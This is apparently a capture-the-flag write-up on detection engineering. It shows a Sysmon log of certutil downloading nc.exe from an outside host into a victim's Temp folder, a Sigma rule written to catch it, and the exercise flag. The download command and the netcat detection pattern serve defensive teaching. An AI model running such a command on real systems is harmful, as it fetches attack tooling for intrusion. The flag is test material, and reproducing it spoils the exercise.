## Attack Log

```bash
{
  "CommandLine": "certutil -urlcache -split -f http://huntmeplz.com/nc.exe C:/Users/victim/AppData/Local/Temp/nc.exe",
  "Company": "Microsoft Corporation",
  "CurrentDirectory": "C:/Users/victim/Downloads/",
  "Description": "CertUtil.exe",
  "EventID": 1,
  "FileVersion": "10.0.17763.1 (WinBuild.160101.0800)",
  "Hashes": "MD5=FD60D24DDCCDFAE396F0D2349F040484,SHA256=555A8B4B7C5E9614E3EF7AF2FAFC6181AA98AD9D10EBFD845D82F33EFEB7E1C7,IMPHASH=E8D77122DFEFBA52E492A9E89B1F9BEB",
  "Image": "C:/Windows/SysWOW64/certutil.exe",
  "IntegrityLevel": "Medium",
  "LogonGuid": "{4bbef3ae-81e4-630c-b94b-100000000000}",
  "LogonId": "0x104bb9",
  "OriginalFileName": "CertUtil.exe",
  "ParentCommandLine": "C:/Windows/System32/cmd.exe /c certutil -urlcache -split -f http://huntmeplz.com/nc.exe",
  "ParentImage": "C:/Windows/SysWOW64/cmd.exe",
  "ParentProcessGuid": "{4bbef3ae-cbcf-630c-020f-000000000e00}",
  "ParentProcessId": "10284",
  "ParentUser": "SIGHUNT/victim",
  "ProcessGuid": "{4bbef3ae-cbcf-630c-060f-000000000e00}",
  "ProcessId": "8892",
  "Product": "Microsoft Windows Operating System",
  "RuleName": "-",
  "TerminalSessionId": "2",
  "User": "SIGHUNT/victim",
  "UtcTime": "2022-08-29 14:23:11.708",
  "id": "evt_certutil_preview"
}
```
##  Sigma Rule (Static Header)
```bash
title: Command and Control - Step 1
description: Execution of certutil.exe for malware download
status: experimental
tags:
    - attack.command_and_control
    - attack.t1105.002
logsource:
    product: windows
    service: sysmon
```
## Detection
```bash
detection:
    selection:
        Image|endswith: 'certutil.exe'
        CommandLine|contains: 'nc.exe'
        EventID|contains : '1'
    condition: selection
```

## Flag
```bash
THM{n0t_just_4_c3rts}
```
